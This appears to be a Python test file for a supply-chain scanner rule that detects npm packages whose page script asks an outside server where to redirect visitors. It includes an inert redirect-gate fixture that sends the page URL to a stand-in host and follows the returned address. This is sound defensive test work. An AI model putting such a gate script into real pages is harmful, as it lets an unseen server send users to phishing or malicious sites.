"""`static.html-redirector` v8 (decision 0049): a page script that asks an outside server where
to send its visitor.

Fixtures are inert, in the shape of `z123-gate@1.0.4`, with a made-up host under
`example.invalid`. Nothing here runs or is served.
"""

import json

from kitsunox.core.models import PackageVersionRef, PublishInfo, Severity, VersionSnapshot
from kitsunox.ecosystems.npm.rules.hosted_page import HtmlRedirector, page_script

SNAP = VersionSnapshot(
    ref=PackageVersionRef(ecosystem="npm", name="gate-x", version="1.0.0"),
    publish=PublishInfo(),
    manifest={"name": "gate-x"},
)
SCRIPT = b"""var API = 'https://gate.example.invalid';
function start() {
  fetch(API + '/scan?u=' + encodeURIComponent(location.href))
    .then(function (r) { return r.json(); })
    .then(function (data) {
      window.location.href = data.redirect_url;
    });
}
start();
"""


def fire(files: dict[str, bytes], **manifest: object) -> list[tuple[str | None, int | None]]:
    packed = json.dumps({"name": "gate-x", "version": "1.0.0", **manifest}).encode()
    found = HtmlRedirector().evaluate_artifact(SNAP, {"package.json": packed, **files})
    return [(e.path, e.line_start) for f in found for e in f.evidence]


def test_a_script_that_asks_where_to_go() -> None:
    assert fire({"gate.js": SCRIPT, "gate.css": b"a{}"}) == [
        ("gate.js", 1),
        ("gate.js", 3),
        ("gate.js", 6),
    ]
    files = {"package.json": b'{"name": "gate-x"}', "gate.js": SCRIPT}
    (finding,) = HtmlRedirector().evaluate_artifact(SNAP, files)
    assert (finding.rule_version, finding.severity, finding.weight) == (8, Severity.MEDIUM, 3.0)
    assert "asks `gate.example.invalid` where to go" in finding.explanation
    assert "harms people who open the page" in finding.explanation


def test_only_in_a_small_package() -> None:
    # an entry or a dependency is one line in `package.json`: neither matters
    assert fire({"gate.js": SCRIPT}, main="gate.js", dependencies={"react": "^19.0.0"}) != []
    # not a hosted page's size, or its documentation
    assert fire({f"f{i}.js": b"1;" for i in range(8)} | {"gate.js": SCRIPT}) == []
    assert fire({"docs/gate.js": SCRIPT, "a.css": b"a{}"}) == []


# `buy-relay-widget@1.0.0`'s shape (benign, a checkout button): it asks its server for the
# product when the page loads, and goes to the address in the answer when it is clicked.
WIDGET = b"""(function (global) {
  var BASE = 'https://pay.example.invalid';
  function mount(el, product) {
    var button = document.createElement('button');
    fetch(BASE + '/products?id=' + product).then(function (r) { return r.json(); })
      .then(function (p) {
        button.onclick = function () {
          location.href = p.url || location.href;
        };
      });
  }
  document.addEventListener('DOMContentLoaded', function () { mount(document.body, 'x'); });
  global.Widget = { mount: mount };
})(window);
"""


def test_a_checkout_button_is_not_one() -> None:
    assert fire({"widget.js": WIDGET}) == []
    by_itself = WIDGET.replace(b"button.onclick = function () {", b"setTimeout(function () {")
    by_itself = by_itself.replace(b"        };\n", b"        }, 0);\n")
    assert fire({"widget.js": by_itself}) != []


def test_a_library_that_starts_it_when_loaded() -> None:
    """An export line changes nothing; a function that is only exported is the library's API."""
    assert fire({"gate.js": SCRIPT + b"export const version = 1;\n"}) != []
    api = SCRIPT.replace(b"\nstart();\n", b"\nmodule.exports = { start };\n")
    assert fire({"gate.js": api}) == []


def test_in_a_page() -> None:
    page = b"<html>\n<body>\n<p>location.href = 1</p>\n<script>\n" + SCRIPT + b"</script></body>"
    assert fire({"index.html": page}) == [("index.html", n) for n in (5, 7, 10)]
    # started by the page's own `onload`, or only by a click on it
    idle = page.replace(b"start();\n", b"\n")
    assert fire({"index.html": idle}) == []
    assert fire({"index.html": idle.replace(b"<body>", b'<body onload="start()">')}) != []
    assert fire({"index.html": idle.replace(b"<p>", b'<p onclick="start()">')}) == []


def test_page_script_keeps_places() -> None:
    page = (
        '<body onload="go()">\n<script>var a = 1</script>\n<b>caf\u00e9</b><script>\nb()</script>'
    )
    script = page_script(page)
    assert len(script) == len(page) and script.count("\n") == page.count("\n")
    assert script.split() == ["go();", "var", "a", "=", "1;", "b();"]
    assert script.index("b()") == page.index("b()")


def test_a_script_inside_an_onload_value_moves_no_line() -> None:
    page = (
        b"<html>\n<body onload='a(\"<script>"
        + b"1;" * 150
        + b"</script>\")'>\n<script>\n"
        + SCRIPT
        + b"</script>\n"
        + b"<p>y</p>\n" * 60
    )
    script = page_script(page.decode())
    assert len(script) == len(page) and script.index("fetch(") == page.index(b"fetch(")
    assert fire({"index.html": page}) == [("index.html", n) for n in (4, 6, 9)]


def test_a_script_that_names_no_location() -> None:
    gate = SCRIPT.replace(b"encodeURIComponent(location.href)", b"1")
    assert fire(
        {"g.js": gate.replace(b"window.location.href = data.redirect_url", b"open(data.u)")}
    )


def test_other_shapes_come_first() -> None:
    """A file with a destination of its own keeps the finding it had."""
    both = SCRIPT + b"location.replace('https://other.example.invalid/');\n"
    (finding,) = HtmlRedirector().evaluate_artifact(SNAP, {"package.json": b"{}", "a.js": both})
    assert "sends the visitor to `other.example.invalid`" in finding.explanation
